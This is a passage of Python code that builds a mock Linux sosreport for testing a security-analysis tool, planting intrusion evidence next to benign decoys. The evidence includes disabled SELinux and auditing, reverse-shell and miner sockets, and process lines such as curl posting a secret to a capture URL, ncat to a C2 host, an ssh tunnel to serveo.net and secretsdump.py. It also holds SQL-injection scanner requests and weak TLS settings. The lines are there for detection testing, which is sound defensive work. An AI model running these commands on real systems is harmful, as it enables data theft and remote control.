                "-rwx------. 1 apache apache system_u:object_r:user_cron_spool_t:s0   3120 Oct 12 03:40 a0000701c7b176\n-rw-------. 1 root   root   system_u:object_r:user_cron_spool_t:s0      6 Oct 12 03:40 .SEQ\n"
                "drwx------. 2 root   root   system_u:object_r:user_cron_spool_t:s0   4096 Sep 10 09:00 spool\n\n/var/spool/at/spool:\ntotal 0\n")
    width = max(len(n) for n, *_r in timers) + 1
    rows = [f"{'NEXT':<27} {'LEFT':<13} {'LAST':<27} {'PASSED':<12} {'UNIT':<{width}} ACTIVATES"]
    rows += [f"{nxt:<27} {'n/a' if nxt == 'n/a' else '28min left':<13} {last:<27} {'n/a' if last == 'n/a' else '41min ago':<12} {name:<{width}} {service}" for name, nxt, last, service in sorted(timers, key=lambda r: r[1])]
    t.write("sos_commands/systemd/systemctl_list-timers_--all", "\n".join(rows) + f"\n\n{len(timers)} timers listed.\n")
    t.write("sos_commands/systemd/ls_-alZR_.lib.systemd", "\n".join(listing) + "\n")
    t.write("sos_commands/systemd/systemctl_list-unit-files", "\n".join(unit_files) + f"\n\n{len(unit_files) - 1} unit files listed.\n")


# --------------------------------------------------------------------------
# SELinux and audit
# --------------------------------------------------------------------------

def write_selinux_audit(t, quiet):
    if quiet:
        t.write("sos_commands/auditd/auditctl_-s", "enabled 2\nfailure 1\npid 701\nrate_limit 0\nbacklog_limit 8192\nlost 0\nbacklog 0\nbacklog_wait_time 60000\nloginuid_immutable 1 locked\n")
        t.write("sos_commands/auditd/auditctl_-l", "-w /etc/passwd -p wa -k identity\n-w /etc/group -p wa -k identity\n-w /etc/sudoers -p wa -k scope\n-w /var/log/lastlog -p wa -k logins\n"
                                                  "-a always,exit -F arch=b64 -S execve -F euid=0 -F auid>=1000 -F auid!=-1 -k privileged\n")
        keep = [l for l in _read(t, "var/log/audit/audit.log").splitlines() if not l.startswith(("type=AVC", "type=ANOM_", "type=USER_AUTH")) and "syscall=257 success=no" not in l]
        t.write("var/log/audit/audit.log", "\n".join(keep) + "\n")
        t.write("sos_commands/selinux/ausearch_-m_avc_-m_user_avc_-m_selinux_err_-i", "<no matches>\n")
        return
    # SELinux: enforcing in the file, permissive now - and the audit log says who switched it
    t.write("sos_commands/selinux/sestatus", "SELinux status:                 enabled\nSELinuxfs mount:                /sys/fs/selinux\nSELinux root directory:         /etc/selinux\n"
            "Loaded policy name:             targeted\nCurrent mode:                   permissive\nMode from config file:          enforcing\nPolicy MLS status:              enabled\n")
    both = _read(t, "sos_commands/selinux/sestatus_-b")     # the same state in the capture the System page reads
    t.write("sos_commands/selinux/sestatus_-b", both.replace("Current mode:                   enforcing", "Current mode:                   permissive"))
    t.write("sos_commands/auditd/auditctl_-s", "enabled 0\nfailure 1\npid 0\nrate_limit 0\nbacklog_limit 8192\nlost 0\nbacklog 0\n")
    t.write("sos_commands/auditd/auditctl_-l", "-a never,task\n")
    ep = 1791774300
    recs = [f"type=MAC_STATUS msg=audit({ep}.101:9901): enforcing=0 old_enforcing=1 auid=990 ses=77 enabled=1 old-enabled=1 lsm=selinux res=1",
            f"type=CONFIG_CHANGE msg=audit({ep + 4}.210:9902): op=set audit_enabled=0 old=1 auid=990 ses=77 subj=unconfined_u:unconfined_r:unconfined_t:s0-s0:c0.c1023 res=1",
            f"type=CONFIG_CHANGE msg=audit({ep + 5}.330:9903): auid=990 ses=77 subj=unconfined_u:unconfined_r:unconfined_t:s0-s0:c0.c1023 op=remove_rule key=\"identity\" list=4 res=1",
            f"type=ANOM_PROMISCUOUS msg=audit({ep + 60}.404:9904): dev=eth0 prom=256 old_prom=0 auid=990 uid=0 gid=0 ses=77"]
    recs += [f"type=USER_AUTH msg=audit({ep - 400 + i}.{500 + i}:{9910 + i}): pid={31000 + i} uid=0 auid=4294967295 ses=4294967295 subj=system_u:system_r:sshd_t:s0-s0:c0.c1023 "
             f"msg='op=PAM:authentication grantors=? acct=\"svcuser\" exe=\"/usr/sbin/sshd\" hostname={ATTACKER} addr={ATTACKER} terminal=ssh res=failed'" for i in range(40)]
    _append(t, "var/log/audit/audit.log", "\n".join(recs) + "\n")


# --------------------------------------------------------------------------
# firewall and sockets
# --------------------------------------------------------------------------

def _ss_line(netid, state, local, peer, proc="", extra="", recvq=0, sendq=0):
    users = f' users:(("{proc[0]}",pid={proc[1]},fd={proc[2]}))' if proc else ""
    return f"{netid:<5} {state:<10} {recvq:<6} {sendq:<6} {local:>28} {peer:<24}{users}{extra}"


def ss_rows(quiet):
    """(the lines of `ss -peaonmi`, the lines of `netstat -W -neopa`) of the same sockets."""
    mem = "\t skmem:(r0,rb131072,t0,tb87040,f0,w0,o0,bl0,d0) cubic wscale:7,7 rto:204 rtt:1.2/0.6 mss:1448 cwnd:10 bytes_acked:4120 segs_out:31 segs_in:28"
    ss = ["Netid State      Recv-Q Send-Q                Local Address:Port                Peer Address:Port Process"]
    ns = ["Active Internet connections (servers and established)", "Proto Recv-Q Send-Q Local Address           Foreign Address         State       User       Inode      PID/Program name     Timer"]

    def add(netid, state, local, peer, proc=None, uid=0, timer="", detail=True):
        extra = (f" timer:({timer})" if timer else "") + (f" uid:{uid}" if uid else "") + f" ino:{20000 + len(ss)} sk:{len(ss):x} <->"
        ss.append(_ss_line(netid, state, local, peer, proc or "", extra))
        if detail and netid == "tcp" and state != "LISTEN":
            ss.append(mem)
        if netid in ("tcp", "udp"):
            nstate = {"ESTAB": "ESTABLISHED", "LISTEN": "LISTEN", "TIME-WAIT": "TIME_WAIT", "CLOSE-WAIT": "CLOSE_WAIT", "SYN-RECV": "SYN_RECV", "SYN-SENT": "SYN_SENT", "UNCONN": ""}[state]
            v6 = "[" in local or local.startswith("*:")
            show = lambda e: e.replace("[::]", "::").replace("[", "").replace("]", "").replace("*:", ":::" if v6 else "0.0.0.0:")   # noqa: E731
            prog = f"{proc[1]}/{proc[0]}" if proc else "-"
            ns.append(f"{netid + ('6' if v6 else ''):<5} {0:>6} {0:>6} {show(local):<23} {show(peer):<23} {nstate:<11} {uid:<10} {20000 + len(ss):<10} {prog:<20} off (0.00/0/0)")

    add("nl", "UNCONN", "rtnl:kernel", "*")
    add("nl", "UNCONN", "rtnl:NetworkManager/901", "*", ("NetworkManager", 901, 11))
    add("u_str", "LISTEN", "/run/systemd/journal/stdout 18325", "* 0", ("systemd", 1, 45))
    add("u_str", "ESTAB", "/run/systemd/journal/stdout 21440", "* 21439", ("systemd-journal", 612, 22))
    add("u_dgr", "UNCONN", "/run/chrony/chronyd.sock 18007", "* 0", ("chronyd", 812, 7))
    add("udp", "UNCONN", "127.0.0.1:323", "0.0.0.0:*", ("chronyd", 812, 5), uid=994)
    add("udp", "UNCONN", "[::1]:323", "[::]:*", ("chronyd", 812, 6), uid=994)
    add("tcp", "LISTEN", "0.0.0.0:22", "0.0.0.0:*", ("sshd", 1001, 3))
    add("tcp", "LISTEN", "[::]:22", "[::]:*", ("sshd", 1001, 4))
    add("tcp", "LISTEN", "0.0.0.0:80", "0.0.0.0:*", ("httpd", 2301, 4))
    add("tcp", "LISTEN", "0.0.0.0:443", "0.0.0.0:*", ("httpd", 2301, 6))
    add("tcp", "LISTEN", "127.0.0.1:9000", "0.0.0.0:*", ("php-fpm", 2401, 8))
    add("tcp", "ESTAB", f"{HOST_ADDR}:22", "192.0.2.77:51000", ("sshd", 7701, 4), timer="keepalive,119min,0")
    for i in range(6):
        add("tcp", "ESTAB", f"{HOST_ADDR}:443", f"203.0.113.{70 + i}:{51800 + i}", ("httpd", 2305 + i % 3, 19 + i), uid=48)
    for i in range(3):
        add("tcp", "TIME-WAIT", f"{HOST_ADDR}:443", f"203.0.113.{80 + i}:{52000 + i}", timer="timewait,31sec,0", detail=False)
    add("tcp", "ESTAB", "198.51.100.10:41822", "198.51.100.20:5432", ("example-worker", 4311, 77), uid=990)
    add("tcp", "ESTAB", "198.51.100.10:41830", "198.51.100.20:5432", ("example-worker", 4312, 31), uid=990)
    add("tcp", "ESTAB", f"{HOST_ADDR}:47010", "192.0.2.53:53", ("httpd", 2305, 40), uid=48)
    if not quiet:
        add("tcp", "LISTEN", "0.0.0.0:6379", "0.0.0.0:*", ("redis-server", 3301, 6), uid=990)
        add("tcp", "LISTEN", "*:23", "*:*", ("in.telnetd", 3350, 3))
        add("udp", "UNCONN", "0.0.0.0:69", "0.0.0.0:*", ("in.tftpd", 3360, 4))
        add("tcp", "LISTEN", "0.0.0.0:31337", "0.0.0.0:*", ("nc", 8805, 3), uid=1000)
        add("tcp", "ESTAB", f"{HOST_ADDR}:50444", f"{C2}:4444", ("bash", 8802, 0), uid=48)
        add("tcp", "ESTAB", f"{HOST_ADDR}:50460", "198.51.100.77:3333", ("kdevtmpfsi", 8801, 9), uid=48)
        add("tcp", "ESTAB", "198.51.100.10:50470", "198.51.100.20:7001", ("example-worker", 4312, 40), uid=990)
        add("tcp", "SYN-SENT", f"{HOST_ADDR}:50480", "198.51.100.99:8444", ("example-worker", 4312, 41), uid=990, detail=False)
        # connections to ports mining pools publish (Security > Processes & Persistence, P14): a program from no
        # package on a port little else uses and on one ordinary software uses too, a packaged program on each kind
        add("tcp", "ESTAB", f"{HOST_ADDR}:50510", f"{POOL}:14444", ("example-cruncher", 8806, 7), uid=990)
        add("tcp", "ESTAB", f"{HOST_ADDR}:50512", "203.0.113.141:5555", ("example-cruncher", 8806, 8), uid=990)
        add("tcp", "ESTAB", "198.51.100.10:50520", "198.51.100.88:3333", ("example-worker", 4312, 42), uid=990)
        add("tcp", "ESTAB", "198.51.100.10:50540", "198.51.100.89:9999", ("example-worker", 4312, 44), uid=990)
        # ... and what must not count: a peer on a private network, a socket that listens on such a port, a client
        # of this host's web server whose own port happens to be 3333
        add("tcp", "ESTAB", "198.51.100.10:50530", f"{PRIVATE_PEER}:4444", ("example-worker", 4312, 43), uid=990)
        add("tcp", "LISTEN", "127.0.0.1:5555", "0.0.0.0:*", ("example-worker", 4200, 13), uid=990)
        add("tcp", "ESTAB", f"{HOST_ADDR}:443", "203.0.113.76:3333", ("httpd", 2306, 30), uid=48)
        for i in range(60):
            add("tcp", "CLOSE-WAIT", "198.51.100.10:8081", f"198.51.100.{30 + i % 8}:{43000 + i}", ("example-worker", 4311, 100 + i), uid=990, detail=False)
        add("tcp", "LISTEN", "198.51.100.10:8081", "0.0.0.0:*", ("example-worker", 4200, 12), uid=990)
        for i in range(55):
            add("tcp", "SYN-RECV", f"{HOST_ADDR}:443", f"203.0.113.{100 + i % 50}:{1024 + i * 7}", detail=False)
        for i in range(120):
            add("tcp", "ESTAB", f"{HOST_ADDR}:443", f"{CROWD}:{30000 + i}", ("httpd", 2305 + i % 3, 200 + i), uid=48, detail=i < 4)
    ns += ["Active UNIX domain sockets (servers and established)", "Proto RefCnt Flags       Type       State         I-Node   PID/Program name     Path",
           "unix  2      [ ACC ]     STREAM     LISTENING     18325    1/systemd            /run/systemd/journal/stdout",
           "unix  3      [ ]         STREAM     CONNECTED     21440    612/systemd-journal  /run/systemd/journal/stdout",
           "unix  2      [ ]         DGRAM                    18007    812/chronyd          /run/chrony/chronyd.sock"]
    return ss, ns


def write_firewall_sockets(t, quiet):
    ss, ns = ss_rows(quiet)
    t.write("sos_commands/networking/ss_-peaonmi", "\n".join(ss) + "\n")
    t.write("sos_commands/networking/netstat_-W_-neopa", "\n".join(ns) + "\n")
    if quiet:
        t.write("sos_commands/firewalld/firewall-cmd_--state", "running\n")
        t.write("sos_commands/firewall_tables/nft_-a_list_ruleset", "table inet firewalld { # handle 1\n\tchain filter_INPUT { # handle 5\n\t\ttype filter hook input priority filter + 10; policy accept;\n"
                "\t\tct state { established, related } accept # handle 20\n\t\tiifname \"lo\" accept # handle 21\n\t\tjump filter_INPUT_ZONES # handle 22\n\t\treject with icmpx admin-prohibited # handle 23\n\t}\n}\n")
        return
    t.write("sos_commands/firewalld/firewall-cmd_--state", "running\n")
    t.write("sos_commands/firewalld/firewall-cmd_--list-all-zones",
            "public\n  target: default\n  icmp-block-inversion: no\n  interfaces: \n  sources: \n  services: cockpit dhcpv6-client ssh\n  ports: \n\n"
            "trusted (active)\n  target: ACCEPT\n  icmp-block-inversion: no\n  interfaces: eth0 eth1\n  sources: \n  services: \n  ports: \n")
    t.write("sos_commands/firewall_tables/nft_-a_list_ruleset", "table inet firewalld { # handle 1\n\tchain filter_INPUT { # handle 5\n\t\ttype filter hook input priority filter + 10; policy accept;\n"
            "\t\tct state { established, related } accept # handle 20\n\t\tiifname \"eth0\" accept # handle 31\n\t\tiifname \"eth1\" accept # handle 32\n\t}\n}\n")
    # eth1 was left promiscuous by a capture (the audit log has the ANOM_PROMISCUOUS record)
    for rel in ("sos_commands/networking/ip_-d_link", "sos_commands/networking/ip_-s_-d_link"):
        text = _read(t, rel)
        if ": eth1: <BROADCAST," in text:
            t.write(rel, text.replace(": eth1: <BROADCAST,", ": eth1: <BROADCAST,PROMISC,", 1))


# --------------------------------------------------------------------------
# web servers: TLS (Security > Web Server TLS, T1-T3)
# --------------------------------------------------------------------------

TLS_HTTPD_VHOST = "shop.example.com"
TLS_NGINX_SERVER = "api.example.net"


def write_tls_servers(t, quiet):
    """httpd as RHEL's packages configure it (mod_ssl's ssl.conf: no SSLProtocol, SSLCipherSuite PROFILE=SYSTEM - the
    crypto policy decides) in both variants. The planted one adds a virtual host that names old protocol versions
    and weak suites and turns compression and insecure renegotiation on, and an nginx (its `nginx -T`, its files and
    its package) whose server still offers TLS 1.0 and 1.1. Its configuration names a key file; the mock holds
    none."""
    t.write("etc/httpd/conf/httpd.conf", "# made-up configuration of the mock\nServerRoot \"/etc/httpd\"\nListen 80\nInclude conf.modules.d/*.conf\nUser apache\nGroup apache\nServerName web-01.example.test\n"
            "<Directory />\n    AllowOverride none\n    Require all denied\n</Directory>\nDocumentRoot \"/var/www/html\"\nIncludeOptional conf.d/*.conf\n")
    t.write("etc/httpd/conf.modules.d/00-ssl.conf", "LoadModule ssl_module modules/mod_ssl.so\n")
    t.write("etc/httpd/conf.d/ssl.conf", "Listen 443 https\nSSLSessionCache         shmcb:/run/httpd/sslcache(512000)\n\n<VirtualHost _default_:443>\nErrorLog logs/ssl_error_log\nSSLEngine on\n"
            "#   The OpenSSL system profile is used by default.  See update-crypto-policies(8) for more details.\n#SSLProtocol all -SSLv3\nSSLHonorCipherOrder on\nSSLCipherSuite PROFILE=SYSTEM\nSSLProxyCipherSuite PROFILE=SYSTEM\n"
            "SSLCertificateFile /etc/pki/tls/certs/localhost.crt\nSSLCertificateKeyFile /etc/pki/tls/private/localhost.key\n</VirtualHost>\n")
    if quiet:
        return
    t.write(f"etc/httpd/conf.d/{TLS_HTTPD_VHOST}.conf", f"# made-up virtual host of the mock\n<VirtualHost *:443>\n    ServerName {TLS_HTTPD_VHOST}\n    SSLEngine on\n    SSLProtocol all -SSLv3\n"
            "    SSLCipherSuite HIGH:MEDIUM:RC4-SHA:DES-CBC3-SHA:!aNULL\n    SSLCompression on\n    SSLInsecureRenegotiation on\n"
            f"    SSLCertificateFile /etc/pki/tls/certs/{TLS_HTTPD_VHOST}.crt\n    SSLCertificateKeyFile /etc/pki/tls/private/{TLS_HTTPD_VHOST}.key\n</VirtualHost>\n")
    main = ("user nginx;\nworker_processes auto;\nerror_log /var/log/nginx/error.log;\npid /run/nginx.pid;\n\nevents {\n    worker_connections 1024;\n}\n\nhttp {\n    sendfile            on;\n"
            "    include             /etc/nginx/mime.types;\n    include /etc/nginx/conf.d/*.conf;\n\n    server {\n        listen       8080;\n        server_name  _;\n        root         /usr/share/nginx/html;\n    }\n}\n")
    site = (f"# made-up server of the mock\nserver {{\n    listen 8443 ssl http2;\n    server_name {TLS_NGINX_SERVER};\n    ssl_certificate \"/etc/nginx/ssl/{TLS_NGINX_SERVER}.crt\";\n"
            f"    ssl_certificate_key \"/etc/pki/nginx/private/{TLS_NGINX_SERVER}.key\";\n    ssl_protocols TLSv1 TLSv1.1 TLSv1.2;\n    ssl_ciphers PROFILE=SYSTEM;\n    location / {{\n        proxy_pass http://127.0.0.1:9000;\n    }}\n}}\n")
    t.write("etc/nginx/nginx.conf", main)
    t.write(f"etc/nginx/conf.d/{TLS_NGINX_SERVER}.conf", site)
    t.write("etc/nginx/mime.types", "types {\n    text/html  html htm;\n}\n")
    t.write("sos_commands/nginx/nginx_-T", "nginx: the configuration file /etc/nginx/nginx.conf syntax is ok\nnginx: configuration file /etc/nginx/nginx.conf test is successful\n"
            f"# configuration file /etc/nginx/nginx.conf:\n{main}\n# configuration file /etc/nginx/mime.types:\ntypes {{\n    text/html  html htm;\n}}\n\n# configuration file /etc/nginx/conf.d/{TLS_NGINX_SERVER}.conf:\n{site}")
    t.write("sos_commands/nginx/nginx_-V", "nginx version: nginx/1.20.1\nbuilt with OpenSSL 3.0.7 1 Nov 2022\nTLS SNI support enabled\n")
    _append(t, "installed-rpms", "nginx-1.20.1-20.el9.x86_64".ljust(70) + "Thu 08 Oct 2026 08:40:00 AM UTC\n")


# --------------------------------------------------------------------------
# after a break-in through a web application: shells under the web server, request-capture services, attack tools,
# secret files in the audit log, the audit rules on the account files, scanners and bursts in the access logs
# (P16, P17, more of P2, A9, A10, W1, W2). A block of its own: write_web_attack() is called last.
# --------------------------------------------------------------------------

AGENT_CLIENT = "203.0.113.50"      # ARTEX's default user agents, then two minutes of path guessing
SQLMAP_CLIENT = "198.51.100.61"    # a scanner that announces itself
OWN_SCANNER = "10.0.0.9"           # a scanner of the site's own, on a private address: listed, and said to be private
PROBE = "10.0.0.5"                 # the monitoring probe: many requests, one path - never listed
BROWSER = "192.0.2.77"             # a person with a browser
CRAWLER = "198.51.100.200"         # many paths in a minute, all answered: not a burst
BROKEN_CLIENT = "192.0.2.80"       # many 404 in a minute on three paths: not a burst
BURST_MINUTES = ("03:11", "03:12")
CAPTURE_URL = "https://webhook.site/3f1c9a52-0d4e-4f6b-9a61-5e2d7c8b1a90"     # a made-up address of the real service's form

# pid -> parent, for the processes of the base mock and of PLANTED_PROCS (everything else: a child of pid 1)
PARENTS = {2305: 2301, 2306: 2301, 2307: 2301, 2410: 2401, 2411: 2401, 4311: 4200, 4312: 4200, 5123: 2305, 7777: 1001, 7812: 7777, 8802: 2306, 8805: 7777, 8808: 7777, 8809: 7777}
# user, pid, parent, command - in both variants: what must never be listed
BENIGN_PROCS = [
    ("root", 2320, 2301, "sh -c /usr/sbin/rotatelogs /var/log/httpd/example_log 86400"),        # a piped log ("|$") of the parent httpd: not listed, counted
    ("root", 2450, 1, "nginx: master process /usr/sbin/nginx"),
    ("nginx", 2451, 2450, "nginx: worker process"),
    ("nginx", 2452, 2450, "nginx: worker process"),
    ("postgres", 2501, 1, "/usr/bin/postgres -D /var/lib/pgsql/data"),
    ("postgres", 2502, 2501, "postgres: checkpointer"),
    ("postgres", 2503, 2501, "postgres: archiver last was 0000000100000002000000A1"),
    ("postgres", 2510, 2503, "sh -c cp pg_wal/0000000100000002000000A2 /mnt/archive/0000000100000002000000A2"),    # archive_command: not listed, counted
    ("svcuser", 2601, 1, "/usr/lib/jvm/jre-17/bin/java -jar /opt/example/example-api.jar"),
    ("svcuser", 2602, 2601, "/usr/lib/jvm/jre-17/bin/java -cp /opt/example/lib/indexer.jar example.Indexer"),      # a JVM started by a JVM
    ("root", 2650, 1, "/usr/local/bin/cloudflared tunnel run example-tunnel"),                  # a named tunnel, not a quick one
    ("user", 2660, 7777, "/usr/bin/python3 /usr/bin/httpx https://www.example.com/health"),     # the Python library's command, not ProjectDiscovery's prober
    ("root", 7701, 1001, "sshd: user [priv]"),                                                  # the session whose socket ss lists (192.0.2.77 to port 22)
]
# ... and in the planted variant
ATTACK_PROCS = [
    ("apache", 8811, 2306, "sh -c id; uname -a; cat /etc/passwd"),                              # P16: a shell under an httpd worker
    ("apache", 8812, 8811, f"curl -s -d @- {CAPTURE_URL}?k={PLANTED_SECRET}"),                  # P16 (through sh) and P17
    ("apache", 8813, 2410, f"ncat {C2} 9001"),                                                  # P16: netcat under a php-fpm pool process
    ("postgres", 2504, 2501, "postgres: example appdb 192.0.2.44(51234) COPY"),                 # a backend: not listed itself
    ("postgres", 8814, 2504, "bash -c id > /var/lib/pgsql/out.txt"),                            # P16: a shell under a PostgreSQL backend
    ("svcuser", 8815, 2601, "sh -c whoami"),                                                    # P16, Medium: under a JVM
    ("user", 8816, 7777, "ngrok http 8080"),                                                    # P17
    ("user", 8817, 7777, "ssh -R 80:localhost:8080 serveo.net"),                                # P17
    ("root", 8818, 1, "/root/go/bin/nuclei -l /root/hosts.txt -silent"),                        # P2
    ("root", 8819, 1, f"/usr/bin/python3 /opt/tools/impacket/examples/secretsdump.py example.test/svc-backup:{PLANTED_SECRET}@192.0.2.50"),     # P2: a script
    ("root", 8820, 1, "/usr/bin/python3 /usr/local/bin/nxc smb 192.0.2.0/24 -u svc-backup"),    # P2: a console script
    # the services whose listening sockets ss lists (Security > Firewall & Exposure, F3 and F4): a socket's "Open the
    # process" on Network > Connections finds them on System > Processes
    ("svcuser", 3301, 1, "/usr/bin/redis-server 0.0.0.0:6379"),
    ("root", 3350, 1, "/usr/sbin/in.telnetd -debug 23"),                                        # -debug: telnetd listens itself, without (x)inetd
    ("root", 3360, 1, "/usr/sbin/in.tftpd -l -s /var/lib/tftpboot"),                            # -l: standalone
]
UIDS = {"root": 0, "apache": 48, "svcuser": 990, "chrony": 994, "user": 1000, "nginx": 993, "postgres": 26}
SCANNER_REQUESTS = 40          # sqlmap's
OWN_SCANNER_REQUESTS = 25
BURST_PATHS = 160              # distinct paths the agent's client asks for in each of BURST_MINUTES
BURST_ERRORS = 152             # ... answered 404 or 403


def _write_parented_processes(t, quiet):
    """The processes of this block in the ps captures, then `ps alxwww` - the capture with the parent PIDs - of
    every process the listing holds."""
    rows = BENIGN_PROCS + ([] if quiet else ATTACK_PROCS)
    _append(t, "sos_commands/process/ps_auxwwwm", "".join(f"{user:<10} {pid:>5} {0.0:>4} {0.1:>4} {64000:>8} {5200:>6} ?        S    03:06   0:{pid % 60:02d} {cmd}\n" for user, pid, _pp, cmd in rows))
    _append(t, "sos_commands/selinux/ps_auxZww", "".join(f"{'system_u:system_r:unconfined_service_t:s0':<31} {user:<10} {pid:>5} {0.0:>4} {0.1:>4} {64000:>8} {5200:>6} ?        S    03:06   0:{pid % 60:02d} {cmd}\n"
                                                           for user, pid, _pp, cmd in rows))
    _append(t, "sos_commands/process/ps_axo_pid_ppid_user_group_lwp_nlwp_start_time_comm_cgroup",
            "".join(f"{pid} {ppid} {user} {user} {pid} 1 03:06 {cmd.split()[0].rsplit('/', 1)[-1].rstrip(':')} 0::/system.slice\n" for user, pid, ppid, cmd in rows))
    parents = dict(PARENTS)
    parents.update({pid: ppid for _u, pid, ppid, _c in rows})
    lines = ["F   UID     PID    PPID PRI  NI    VSZ   RSS WCHAN  STAT TTY        TIME COMMAND"]
    for line in _read(t, "sos_commands/process/ps_auxwwwm").splitlines()[1:]:
        parts = line.split(None, 10)
        if len(parts) < 11 or not parts[1].isdigit():
            continue                    # a thread's line of `ps m`
        user, pid, vsz, rss, stat, time, cmd = parts[0], int(parts[1]), parts[4], parts[5], parts[7], parts[9], parts[10]
        lines.append(f"{4 if user == 'root' else 0}  {UIDS.get(user, 1000):>4} {pid:>7} {parents.get(pid, 0 if pid == 1 else 1):>7}  20   0 {vsz:>6} {rss:>5} -      {stat:<4} ?        {time:>6} {cmd}")
    t.write("sos_commands/process/ps_alxwww", "\n".join(lines) + "\n")


def _access_line(client, clock, request, status, agent, size=1843):
    return f'{client} - - [12/Oct/2026:{clock} +0000] "{request} HTTP/1.1" {status} {size} "-" "{agent}"'


def access_log_lines(quiet):
    """The lines of var/log/httpd/access_log (combined log format), in the order of their time."""
    firefox = "Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0"
    rows = []                           # (seconds of the day, line)

    def add(client, second, request, status, agent):
        clock = f"{second // 3600:02d}:{second % 3600 // 60:02d}:{second % 60:02d}"
        rows.append((second, _access_line(client, clock, request, status, agent)))

    base = 3 * 3600
    pages = ["/", "/shop/", "/shop/cart", "/shop/item/1042", "/shop/item/1043", "/about", "/contact", "/static/app.css", "/static/app.js", "/favicon.ico", "/account/login", "/account/orders"]
    for i in range(40):                 # a person: a few pages over twenty minutes
        add(BROWSER, base + 300 + i * 30, "GET " + pages[i % len(pages)], 200, firefox)
    for i in range(600):                # the monitoring probe: 120 requests a minute for five minutes, one path
        add(PROBE, base + 480 + i // 2, "GET /healthz", 200, "example-monitor/2.1")
    for i in range(130):                # a crawler: 130 paths in one minute, every one answered
        add(CRAWLER, base + 1200 + i * 59 // 130, f"GET /catalog/page-{i}", 200, "ExampleBot/1.0 (+https://www.example.com/bot)")
    for i in range(80):                 # a client with stale links: 80 answers 404 in one minute, three paths
        add(BROKEN_CLIENT, base + 1320 + i * 59 // 80, f"GET /old/report-{i % 3}.pdf", 404, firefox)
    if not quiet:
        for i in range(3):              # ARTEX reading the page titles of what it found
            add(AGENT_CLIENT, base + 540 + i, "GET /", 200, "artex-enrich/0.3")
        for i in range(12):             # ... and its agents' own web-fetch tool
            add(AGENT_CLIENT, base + 560 + i * 3, f"GET /api/v1/users?page={i}&token={PLANTED_SECRET}", 200 if i % 4 else 401, "norma/1.0")
        for minute in BURST_MINUTES:    # two minutes of path guessing, the user agent changed to an ordinary tool's
            start = int(minute[:2]) * 3600 + int(minute[3:]) * 60
            for i in range(BURST_PATHS):
                status = 200 if i >= BURST_ERRORS else (403 if i % 12 == 0 else 404)
                add(AGENT_CLIENT, start + i * 59 // BURST_PATHS, f"GET /{minute[3:]}/guess-{i}.php?debug={PLANTED_SECRET}", status, "curl/8.5.0")
        for i in range(SCANNER_REQUESTS):
            add(SQLMAP_CLIENT, base + 900 + i * 2, f"GET /shop/item.php?id=1%27%20AND%20{i}%3D{i}&k={PLANTED_SECRET}", 500 if i % 5 == 0 else 200, "sqlmap/1.8.4#stable (https://sqlmap.org)")
        for i in range(OWN_SCANNER_REQUESTS):
            add(OWN_SCANNER, base + 1500 + i, f"GET /nmaplowercheck{i}", 404, "Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)")
    return [line for _second, line in sorted(rows, key=lambda r: r[0])]


def _audit_event(epoch, serial, exe, uid, auid, name, ok=True, cwd="/", key='"example-secrets"'):
    """The records of one audit event that opened a file: SYSCALL, CWD, PATH, PROCTITLE."""
    comm = exe.rsplit("/", 1)[-1]
    result = "success=yes exit=3" if ok else "success=no exit=-13"
    stamp = f"msg=audit({epoch}.{serial % 1000:03d}:{serial})"
    return [f'type=SYSCALL {stamp}: arch=c000003e syscall=257 {result} a0=ffffff9c a1=7ffd5e0a1c40 a2=0 a3=0 items=1 ppid=1 pid={serial} auid={auid} uid={uid} gid={uid} euid={uid} suid={uid} fsuid={uid} egid={uid} sgid={uid} '
            f'fsgid={uid} tty=(none) ses=4294967295 comm="{comm}" exe="{exe}" subj=system_u:system_r:unconfined_service_t:s0 key={key}',
            f'type=CWD {stamp}: cwd="{cwd}"',
            f'type=PATH {stamp}: item=0 name="{name}" inode={100000 + serial} dev=fd:00 mode=0100600 ouid=0 ogid=0 rdev=00:00 obj=system_u:object_r:etc_t:s0 nametype=NORMAL cap_fp=0 cap_fi=0 cap_fe=0 cap_fver=0 cap_frootid=0',
            f'type=PROCTITLE {stamp}: proctitle={comm.encode().hex().upper()}']


def audit_secret_records(quiet):
    """Audit events on secret files. In both variants, what must not be listed: usermod on /etc/shadow (one kind), git
    on two kinds, a backup that reaches three kinds hours apart. Planted: `cat`, run by the web server's account with
    no login uid, on five kinds within two minutes - two of them refused."""
    ep = 1791774300
    events = [(ep - 7200, 9951, "/usr/sbin/usermod", 0, 1000, "/etc/shadow", True, "/root"),
              (ep - 5000, 9952, "/usr/bin/git", 1000, 1000, "/home/user/.git-credentials", True, "/home/user/project"),
              (ep - 4990, 9953, "/usr/bin/git", 1000, 1000, ".env", True, "/home/user/project"),
              (ep - 20000, 9954, "/usr/libexec/example-backup", 0, 4294967295, "/etc/shadow", True, "/"),
              (ep - 16400, 9955, "/usr/libexec/example-backup", 0, 4294967295, "/root/.pgpass", True, "/"),
              (ep - 12800, 9956, "/usr/libexec/example-backup", 0, 4294967295, "/root/.my.cnf", True, "/")]
    if not quiet:
        events += [(ep + 700, 9961, "/usr/bin/cat", 48, 4294967295, "/etc/shadow", False, "/var/www/html"),
                   (ep + 715, 9962, "/usr/bin/cat", 48, 4294967295, ".env", True, "/var/www/html"),
                   (ep + 731, 9963, "/usr/bin/cat", 48, 4294967295, "/var/www/html/wp-config.php", True, "/var/www/html"),
                   (ep + 760, 9964, "/usr/bin/cat", 48, 4294967295, "/home/user/.ssh/id_rsa", False, "/var/www/html"),
                   (ep + 790, 9965, "/usr/bin/cat", 48, 4294967295, "/home/user/.aws/credentials", False, "/var/www/html")]
    # the quiet host's rules name no key (-w <file> -p r without -k): its records carry key=(null), and A14 has nothing to summarise
    return [line for event in events for line in _audit_event(*event, key="(null)" if quiet else '"example-secrets"')]


def write_web_attack(t, quiet):
    _write_parented_processes(t, quiet)
    # the access logs: httpd's (combined), its TLS virtual host's and nginx's - ordinary traffic in both variants
    firefox = "Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0"
    t.write("var/log/httpd/access_log", "\n".join(access_log_lines(quiet)) + "\n")
    t.write("var/log/httpd/ssl_access_log", "\n".join(_access_line(BROWSER, f"03:{20 + i // 4:02d}:{i % 4 * 15:02d}", "GET " + p, 200, firefox)
                                                      for i, p in enumerate(["/account/login", "/account/orders", "/account/orders/7781", "/static/app.css", "/account/logout"])) + "\n")
